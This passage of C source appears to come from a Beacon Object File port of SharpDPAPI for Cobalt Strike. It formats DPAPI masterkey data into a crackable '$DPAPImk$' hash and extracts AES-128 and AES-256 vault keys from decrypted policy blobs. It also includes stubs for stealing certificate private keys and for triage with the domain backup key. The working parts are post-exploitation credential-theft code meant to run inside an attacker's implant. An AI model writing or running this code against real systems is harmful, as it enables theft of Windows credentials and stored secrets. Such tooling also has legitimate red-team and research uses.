    char* salt_hex = bytes_to_hex(salt, salt_len);
    char* enc_hex = bytes_to_hex(enc_data, enc_len);

    if (!salt_hex || !enc_hex) {
        if (salt_hex) intFree(salt_hex);
        if (enc_hex) intFree(enc_hex);
        return NULL;
    }

    /* Build hash string */
    int total_len = 64 + strlen(sid) + strlen(salt_hex) + strlen(enc_hex);
    char* hash = (char*)intAlloc(total_len);
    if (hash) {
        sprintf(hash, "$DPAPImk$%d*%s*%s*%d*%d*%d*%s",
                version, sid, salt_hex, rounds, alg_hash, alg_crypt, enc_hex);
    }

    intFree(salt_hex);
    intFree(enc_hex);
    return hash;
}

/* ============================================================
 * Certificate Parsing (stubs for Phase 3)
 * ============================================================ */

BOOL describe_dpapi_cert_private_key(const BYTE* data, int data_len,
                                     MASTERKEY_CACHE* cache,
                                     BOOL is_machine,
                                     char** output,
                                     BYTE** private_key, int* pk_len) {
    /* TODO: Implement in Phase 3 */
    return FALSE;
}

BOOL describe_certificate(const BYTE* cert_data, int cert_len,
                          const BYTE* private_key, int pk_len,
                          char** output) {
    /* TODO: Implement in Phase 3 */
    return FALSE;
}

BOOL describe_cng_cert_blob(const BYTE* data, int data_len,
                            MASTERKEY_CACHE* cache,
                            char** output) {
    /* TODO: Implement in Phase 3 */
    return FALSE;
}

BOOL describe_capi_cert_blob(const BYTE* data, int data_len,
                             MASTERKEY_CACHE* cache,
                             char** output) {
    /* TODO: Implement in Phase 3 */
    return FALSE;
}

/* ============================================================
 * PVK Triage (stub for Phase 2)
 * ============================================================ */

BOOL pvk_triage(const BYTE* pvk_data, int pvk_len,
                MASTERKEY_CACHE* cache,
                char** output) {
    /* TODO: Implement domain backup key triage */
    return FALSE;
}

/* ============================================================
 * Policy blob parsing
 * ============================================================ */

BOOL parse_dec_policy_blob(const BYTE* data, int data_len,
                           BYTE** aes128_key, BYTE** aes256_key) {
    /* Decrypted policy blob with "KDBM" signature at offset 12 holds
     * the vault AES-128 key at [24..40] and AES-256 key further along
     * (SharpDPAPI ParseDecPolicyBlob) */
    if (!data || data_len < 96 || !aes128_key || !aes256_key) return FALSE;
    if (memcmp(data + 12, "KDBM", 4) != 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "    [X] Unsupported decrypted policy blob format\n");
        return FALSE;
    }

    int offset = 20;
    DWORD aes128_len = *(DWORD*)(data + offset); offset += 4;
    if (aes128_len != 16 || offset + 16 > data_len) return FALSE;
    *aes128_key = (BYTE*)intAlloc(16);
    if (!*aes128_key) return FALSE;
    memcpy(*aes128_key, data + offset, 16);
    offset += 16;

    offset += 20; /* second key entry header */
    DWORD aes256_len = *(DWORD*)(data + offset); offset += 4;
    if (aes256_len != 32 || offset + 32 > data_len) {
        intFree(*aes128_key);
        *aes128_key = NULL;
        return FALSE;
    }
    *aes256_key = (BYTE*)intAlloc(32);
    if (!*aes256_key) {
        intFree(*aes128_key);
        *aes128_key = NULL;
        return FALSE;
    }
    memcpy(*aes256_key, data + offset, 32);
    return TRUE;
}
